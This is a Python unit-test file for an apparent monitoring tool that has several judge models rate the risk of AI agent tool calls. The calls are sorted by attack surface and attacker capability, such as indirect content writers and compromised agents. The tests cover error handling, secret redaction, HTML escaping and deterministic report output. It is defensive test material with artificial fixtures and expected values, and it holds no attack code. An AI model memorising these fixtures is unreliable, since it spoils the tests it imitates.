            "baseline_secondary_disagreement_rate": None,
            "primary_secondary_disagreement_rate": None,
        }
        self.assertEqual(
            report["dimensions"]["attack_surface"],
            {
                "benign": agreement,
                "external_content": majority,
                "memory": insufficient,
                "repository": tiebreak,
            },
        )
        self.assertEqual(
            report["dimensions"]["attacker_capability"],
            {
                "benign_user": agreement,
                "compromised_agent": tiebreak,
                "indirect_content_writer": {
                    "event_count": 2,
                    "secondary_invocation_count": 2,
                    "secondary_available_count": 1,
                    "recommendation_counts": {"insufficient_judges": 1, "majority": 1},
                    "recommended_risk_counts": {"high": 1, "medium": 1},
                    "baseline_primary_disagreement_rate": 0.5,
                    "baseline_secondary_disagreement_rate": 0.0,
                    "primary_secondary_disagreement_rate": 0.0,
                },
            },
        )
        self.assertEqual(
            report["dimensions"]["tool_category"],
            {"fs.read": agreement, "git.push": tiebreak, "memory.write": insufficient, "net.fetch": majority},
        )

    def test_failure_states_and_safe_error_codes(self):
        baseline, primary, secondary = self._providers()
        invalid = _config(local=True)
        invalid["prompt_contract"]["goals"] = []
        invalid_report = build_alignment_ensemble_report(
            config=invalid,
            scenarios_dir=self.scenarios,
            primary_provider=primary,
            secondary_provider=secondary,
            baseline_provider=baseline,
        )
        self.assertEqual(invalid_report["status"], "contract_invalid")
        self.assertEqual(invalid_report["error_code"], "alignment_contract_invalid")
        self.assertFalse(invalid_report["successful"])
        self.assertEqual(invalid_report["rows"], [])
        self.assertEqual(invalid_report["summary"]["contract_invalid_count"], 1)

        primary_failure = _CountingProvider(
            f"primary-failure-{SECRET}",
            {tool: OSError(RAW_PROMPT) for tool in ("fs.read", "net.fetch", "git.push", "memory.write")},
        )
        primary_report = build_alignment_ensemble_report(
            config=self._loaded_config(),
            scenarios_dir=self.scenarios,
            primary_provider=primary_failure,
            secondary_provider=secondary,
            baseline_provider=baseline,
        )
        self.assertEqual(primary_report["status"], "primary_unavailable")
        self.assertEqual(primary_report["error_code"], "primary_provider_unavailable")
        self.assertFalse(primary_report["successful"])
        self.assertEqual(secondary.call_count, 0)
        self.assertEqual(primary_failure.call_count, 4)
        self.assertEqual(primary_report["summary"]["primary_unavailable_count"], 4)
        self.assertEqual(primary_report["summary"]["secondary_invocation_count"], 0)
        self.assertEqual(primary_report["summary"]["secondary_unavailable_count"], 0)
        self.assertEqual(primary_report["summary"]["recommendation_basis_counts"], {})
        expected_baselines = ((0.95, "low"), (0.15, "high"), (0.45, "medium"), (0.85, "low"))
        for index, (row, expected_baseline) in enumerate(zip(primary_report["rows"], expected_baselines)):
            with self.subTest(primary_failure_row=index):
                self.assertEqual(row["status"], "primary_unavailable")
                self.assertEqual(row["primary_status"], "unavailable")
                self.assertEqual(row["primary_error_code"], "primary_provider_unavailable")
                self.assertEqual(row["secondary_status"], "not_invoked_primary_unavailable")
                self.assertEqual((row["baseline_score"], row["baseline_risk"]), expected_baseline)
                self.assertIsNone(row["primary_score"])
                self.assertIsNone(row["primary_risk"])
                self.assertIsNone(row["baseline_primary_risk_disagreement"])
                self.assertIsNone(row["baseline_secondary_risk_disagreement"])
                self.assertIsNone(row["primary_secondary_risk_disagreement"])

        report, _, _, _ = self._report()
        self.assertEqual(report["status"], "secondary_unavailable")
        self.assertEqual(report["error_code"], "secondary_provider_unavailable")
        self.assertFalse(report["successful"])
        failed_row = report["rows"][3]
        self.assertEqual(failed_row["status"], "secondary_unavailable")
        self.assertEqual(failed_row["secondary_status"], "unavailable")
        self.assertEqual(failed_row["secondary_error_code"], "secondary_provider_unavailable")
        self.assertEqual(failed_row["baseline_score"], 0.85)
        self.assertEqual(failed_row["baseline_risk"], "low")
        self.assertEqual(failed_row["primary_score"], 0.6)
        self.assertEqual(failed_row["primary_risk"], "medium")
        self.assertTrue(failed_row["baseline_primary_risk_disagreement"])
        self.assertIsNone(failed_row["baseline_secondary_risk_disagreement"])
        self.assertIsNone(failed_row["primary_secondary_risk_disagreement"])
        self.assertEqual(report["summary"]["primary_unavailable_count"], 0)
        self.assertEqual(report["summary"]["secondary_unavailable_count"], 1)
        self.assertEqual(report["summary"]["secondary_invocation_count"], 3)
        self.assertEqual(
            [(row["primary_status"], row["secondary_status"]) for row in report["rows"]],
            [("available", "not_triggered"), ("available", "available"), ("available", "available"), ("available", "unavailable")],
        )

        for payload in (invalid_report, primary_report, report):
            serialized = render_alignment_ensemble_json(payload)
            for forbidden in (SECRET, PRIVATE_PATH, QUERY_SECRET, RAW_PROMPT, str(TEMP_PORT)):
                self.assertNotIn(forbidden, serialized)

    def test_untrusted_labels_are_opaque_and_html_is_escaped(self):
        report, _, _, _ = self._report()
        self.assertEqual(report["schema_version"], "alignment_ensemble_report.v1")
        self.assertEqual(report["primary_provider"], _opaque("provider", f"primary-{SECRET}"))
        self.assertEqual(report["secondary_provider"], _opaque("provider", f"secondary-{SECRET}"))
        self.assertEqual(report["primary_model"], _opaque("model", f"primary-model-{SECRET}"))
        self.assertEqual(report["secondary_model"], _opaque("model", f"secondary-model-{SECRET}"))
        self.assertEqual(report["rows"][1]["baseline_conflicts"], [_opaque("conflict", "baseline-gap")])
        self.assertEqual(report["rows"][1]["primary_conflicts"], [_opaque("conflict", "primary-gap")])
        self.assertEqual(report["rows"][1]["secondary_conflicts"], [_opaque("conflict", "secondary-gap")])
        rendered_json = render_alignment_ensemble_json(report)
        rendered_html = render_alignment_ensemble_html(report)
        self.assertIn(_opaque("scenario", "safe <read>"), rendered_html)
        self.assertNotIn("safe <read>", rendered_html)
        self.assertNotIn("risky & fetch", rendered_html)
        self.assertIn("&quot;schema_version&quot;", rendered_html)
        self.assertNotIn('"schema_version"', rendered_html)

        combined = rendered_json + rendered_html
        for forbidden in (
            SECRET,
            PRIVATE_PATH,
            QUERY_SECRET,
            RAW_PROMPT,
            str(TEMP_PORT),
            f"primary-{SECRET}",
            f"secondary-model-{SECRET}",
            "baseline-gap",
            "primary-gap",
            "secondary-gap",
        ):
            with self.subTest(forbidden=forbidden):
                self.assertNotIn(forbidden, combined)

    def test_known_provider_taxonomy_is_preserved_in_identity_and_provenance(self):
        baseline, primary, secondary = self._providers()
        primary.name = "http_json_alignment_provider"
        secondary.name = "openai_compatible_alignment_provider"
        primary.provenance = {
            "provider": "http_json_alignment_provider",
            "model": f"primary-provenance-model-{SECRET}",
        }
        secondary.provenance = {
            "provider": "openai_compatible_alignment_provider",
            "model": f"secondary-provenance-model-{SECRET}",
        }
        report = build_alignment_ensemble_report(
            config=self._loaded_config(),
            scenarios_dir=self.scenarios,
            primary_provider=primary,
            secondary_provider=secondary,
            baseline_provider=baseline,
        )
        self.assertEqual(report["primary_provider"], "http_json_alignment_provider")
        self.assertEqual(report["secondary_provider"], "openai_compatible_alignment_provider")
        self.assertEqual(
            report["provenance"]["primary"]["provider"],
            "http_json_alignment_provider",
        )
        self.assertEqual(
            report["provenance"]["secondary"]["provider"],
            "openai_compatible_alignment_provider",
        )
        self.assertEqual(
            report["provenance"]["primary"]["model"],
            _opaque("model", f"primary-provenance-model-{SECRET}"),
        )
        self.assertEqual(
            report["provenance"]["secondary"]["model"],
            _opaque("model", f"secondary-provenance-model-{SECRET}"),
        )

        baseline, primary, secondary = self._providers()
        primary.name = "local_semantic_frame_v1"
        primary.provenance = {"provider": "local_semantic_frame_v1"}
        local_report = build_alignment_ensemble_report(
            config=self._loaded_config(),
            scenarios_dir=self.scenarios,
            primary_provider=primary,
            secondary_provider=secondary,
            baseline_provider=baseline,
        )
        self.assertEqual(local_report["primary_provider"], "local_semantic_frame_v1")
        self.assertEqual(
            local_report["provenance"]["primary"]["provider"],
            "local_semantic_frame_v1",
        )

    def test_unknown_provider_provenance_is_opaque(self):
        baseline, primary, secondary = self._providers()
        primary.provenance = {"provider": f"unknown-primary-{SECRET}"}
        secondary.provenance = {"provider": f"unknown-secondary-{SECRET}"}
        report = build_alignment_ensemble_report(
            config=self._loaded_config(),
            scenarios_dir=self.scenarios,
            primary_provider=primary,
            secondary_provider=secondary,
            baseline_provider=baseline,
        )
        self.assertEqual(
            report["provenance"]["primary"]["provider"],
            _opaque("provider", f"unknown-primary-{SECRET}"),
        )
        self.assertEqual(
            report["provenance"]["secondary"]["provider"],
            _opaque("provider", f"unknown-secondary-{SECRET}"),
        )

    def test_provenance_fields_are_individually_sanitized_and_json_is_strict(self):
        baseline, primary, secondary = self._providers()
        primary.provenance = {
            "provider": f"unknown-primary-{SECRET}",
            "endpoint_origin": f"https://[{SECRET}",
            "endpoint_path_sha256": f"BAD-{SECRET}",
            "timeout_seconds": float("nan"),
            "failure_mode": [SECRET],
            "required": "true",
            "auth_configured": 1,
            "model": f"primary-model-{SECRET}",
            "arbitrary_evidence": SECRET,
        }
        secondary.provenance = {
            "provider": "openai_compatible_alignment_provider",
            "endpoint_origin": f"https://judge.example/v1?token={SECRET}",
            "endpoint_path_sha256": "a" * 64,
            "timeout_seconds": 2.5,
            "failure_mode": "fallback",
            "required": True,
            "auth_configured": False,
            "model": f"secondary-model-{SECRET}",
        }
        report = build_alignment_ensemble_report(
            config=self._loaded_config(),
            scenarios_dir=self.scenarios,
            primary_provider=primary,
            secondary_provider=secondary,
            baseline_provider=baseline,
        )

        self.assertEqual(
            report["provenance"]["primary"],
            {
                "provider": _opaque("provider", f"unknown-primary-{SECRET}"),
                "model": _opaque("model", f"primary-model-{SECRET}"),
            },
        )
        self.assertEqual(
            report["provenance"]["secondary"],
            {
                "endpoint_path_sha256": "a" * 64,
                "timeout_seconds": 2.5,
                "failure_mode": "fallback",
                "required": True,
                "auth_configured": False,
                "endpoint_origin": "https://judge.example",
                "provider": "openai_compatible_alignment_provider",
                "model": _opaque("model", f"secondary-model-{SECRET}"),
            },
        )
        serialized = render_alignment_ensemble_json(report)
        self.assertNotIn(SECRET, serialized)
        self.assertNotIn("NaN", serialized)
        json.loads(
            serialized,
            parse_constant=lambda value: self.fail(f"non-standard JSON constant: {value}"),
        )

    def test_malformed_primary_results_are_provider_unavailable_without_secondary_calls(self):
        for malformed in (None, {}, [], "not-an-alignment-result"):
            baseline, _, secondary = self._providers()
            primary = _RawProvider(malformed)
            report = build_alignment_ensemble_report(
                config=self._loaded_config(),
                scenarios_dir=self.scenarios,
                primary_provider=primary,
                secondary_provider=secondary,
                baseline_provider=baseline,
            )
            with self.subTest(result_type=type(malformed).__name__):
                self.assertEqual(report["status"], "primary_unavailable")
                self.assertEqual(report["error_code"], "primary_provider_unavailable")
                self.assertEqual(report["summary"]["primary_unavailable_count"], 4)
                self.assertEqual(secondary.call_count, 0)
                self.assertTrue(all(
                    row["secondary_status"] == "not_invoked_primary_unavailable"
                    for row in report["rows"]
                ))

    def test_malformed_secondary_result_preserves_baseline_and_primary_results(self):
        for malformed in (None, {}, [], "not-an-alignment-result"):
            baseline, primary, _ = self._providers()
            secondary = _RawProvider(malformed)
            report = build_alignment_ensemble_report(
                config=self._loaded_config(),
                scenarios_dir=self.scenarios,
                primary_provider=primary,
                secondary_provider=secondary,
                baseline_provider=baseline,
            )
            unavailable = [row for row in report["rows"] if row["secondary_status"] == "unavailable"]
            with self.subTest(result_type=type(malformed).__name__):
                self.assertEqual(report["status"], "secondary_unavailable")
                self.assertEqual(report["error_code"], "secondary_provider_unavailable")
                self.assertEqual(secondary.call_count, 3)
                self.assertEqual(len(unavailable), 3)
                self.assertEqual(
                    [(row["baseline_risk"], row["primary_risk"]) for row in unavailable],
                    [("high", "high"), ("medium", "high"), ("low", "medium")],
                )
                self.assertTrue(all(
                    row["recommended_risk"] is not None
                    and row["recommendation_basis"] == "insufficient_judges"
                    and row["secondary_error_code"] == "secondary_provider_unavailable"
                    for row in unavailable
                ))

    def test_unknown_taxonomy_values_are_stable_opaque_identifiers(self):
        tool_marker = f"unknown-tool-{SECRET}"
        surface_marker = f"unknown-surface-{SECRET}"
        capability_marker = f"unknown-capability-{SECRET}"
        _write_json(
            self.scenarios / "05-unknown.json",
            _scenario(
                "unknown taxonomy",
                tool_marker,
                "allow",
                surface_marker,
                capability_marker,
                {"path": PRIVATE_PATH},
            ),
        )
        baseline, primary, secondary = self._providers()
        canonical = canonical_tool_name(tool_marker)
        baseline.results[canonical] = (0.9, "low", ())
        primary.results[canonical] = (0.9, "low", ())
        report = build_alignment_ensemble_report(
            config=self._loaded_config(),
            scenarios_dir=self.scenarios,
            primary_provider=primary,
            secondary_provider=secondary,
            baseline_provider=baseline,
        )
        row = report["rows"][-1]
        self.assertEqual(row["scenario"], _opaque("scenario", "unknown taxonomy"))
        self.assertEqual(row["tool"], _opaque("tool", canonical))
        self.assertEqual(row["canonical_tool"], _opaque("tool", canonical))
        self.assertEqual(row["attack_surface"], _opaque("surface", surface_marker))
        self.assertEqual(row["attacker_capability"], _opaque("capability", capability_marker))
        first = render_alignment_ensemble_json(report)

        baseline, primary, secondary = self._providers()
        baseline.results[canonical] = (0.9, "low", ())
        primary.results[canonical] = (0.9, "low", ())
        second = render_alignment_ensemble_json(
            build_alignment_ensemble_report(
                config=self._loaded_config(),
                scenarios_dir=self.scenarios,
                primary_provider=primary,
                secondary_provider=secondary,
                baseline_provider=baseline,
            )
        )
        self.assertEqual(first, second)
        combined = first + render_alignment_ensemble_html(report)
        for forbidden in (tool_marker, canonical, surface_marker, capability_marker):
            with self.subTest(forbidden=forbidden):
                self.assertNotIn(forbidden, combined)

    def test_renderers_and_pair_writer_are_byte_deterministic(self):
        first_report, _, _, _ = self._report()
        second_report, _, _, _ = self._report()
        self.assertEqual(render_alignment_ensemble_json(first_report), render_alignment_ensemble_json(second_report))
        self.assertEqual(render_alignment_ensemble_html(first_report), render_alignment_ensemble_html(second_report))

        json_path = self.root / "report.json"
        html_path = self.root / "report.html"
        write_alignment_ensemble_report(first_report, json_path=json_path, html_path=html_path)
        first_bytes = (json_path.read_bytes(), html_path.read_bytes())
        write_alignment_ensemble_report(second_report, json_path=json_path, html_path=html_path)
        self.assertEqual(first_bytes, (json_path.read_bytes(), html_path.read_bytes()))

    def test_pair_writer_second_replace_failure_restores_prior_pair_and_cleans_temps(self):
        report, _, _, _ = self._report()
        json_path = self.root / "report.json"
        html_path = self.root / "report.html"
        write_alignment_ensemble_report(report, json_path=json_path, html_path=html_path)
        previous = (json_path.read_bytes(), html_path.read_bytes())
        updated_report = {**report, "status": "updated-test-status"}
        updated_json = render_alignment_ensemble_json(updated_report).encode("utf-8")
        self.assertNotEqual(previous[0], updated_json)
        from traceguard import evidence_publication

        original_replace = evidence_publication.os.replace
        failed = False
        json_was_published = False

        def fail_html_destination_replace(source, destination, **kwargs):
            nonlocal failed, json_was_published
            if kwargs.get("dst_dir_fd") is None:
                destination_path = Path(destination)
            else:
                destination_path = Path(f"/proc/self/fd/{kwargs['dst_dir_fd']}") / str(destination)
            if destination_path.resolve() == html_path and not failed:
                failed = True
                json_was_published = json_path.read_bytes() == updated_json
                raise OSError("injected html destination failure")
            return original_replace(source, destination, **kwargs)

        with patch.object(evidence_publication.os, "replace", side_effect=fail_html_destination_replace):
            with self.assertRaisesRegex(OSError, "injected html destination failure"):
                write_alignment_ensemble_report(updated_report, json_path=json_path, html_path=html_path)
        self.assertTrue(failed)
        self.assertTrue(json_was_published)
        self.assertEqual(previous, (json_path.read_bytes(), html_path.read_bytes()))
        for suffix in ("tmp", "backup", "source"):
            self.assertEqual(list(self.root.glob(f".*.{suffix}")), [])
        self.assertEqual(list(self.root.glob(".*")), [])


if __name__ == "__main__":
    unittest.main()
